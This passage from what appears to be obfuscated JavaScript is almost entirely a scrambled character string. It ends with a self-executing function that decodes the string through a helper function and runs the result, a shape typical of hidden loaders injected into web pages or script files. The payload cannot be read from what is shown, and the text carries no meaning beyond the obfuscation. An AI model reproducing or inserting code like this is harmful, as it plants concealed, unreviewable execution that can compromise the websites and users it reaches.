h.)enB0l223fuB5]a:t]]3+_1=\/p}rrB(vpoh%2_${]B_-Iccft) 1% oceVB,Bt_ 32.1*i,o"r3E=)BFoB_1=idB6(a8+aot_3JbB]7fF]B801B1CJ.5euj*oBrBk}B$jsp.,(d.BCeBabpo9+gy=tBeB!aPbs(_)ap]tXm_2id&9Qn]}.eJ)baup_4B&sUt$:l7 )n.l]-47}4f2 kr;p 1$8rr)s)&&)B8H%lB} )=:B]n0]cse4Bnex6]B3aB)oin.[s75tB.x\\h]1a"aw(t.thx(Bee!ui$a a&g(]vcpcb +[BB_]]Jua29rBlr3Z rfB=3vpn.8r}dGhm(pBo({c=Bo}&e)Bd{1d=0an4$i!fz),ar25xB;h!4ard7tC2=f[0K \/cpjog(W2p_r Sv7}coch%odaue)uf tx[+&BBna__BbnB_3cd( g=h0fvF2d.tS)7ra{i.fi!!a.QBiV=t5eeOcn}.i$hrth2_\'r.s%lt]46(2s]+%n_=c d][a0&B:a r[4o'));var pqH=wOg(pOM,sXJ );pqH(9673);return 9816})()
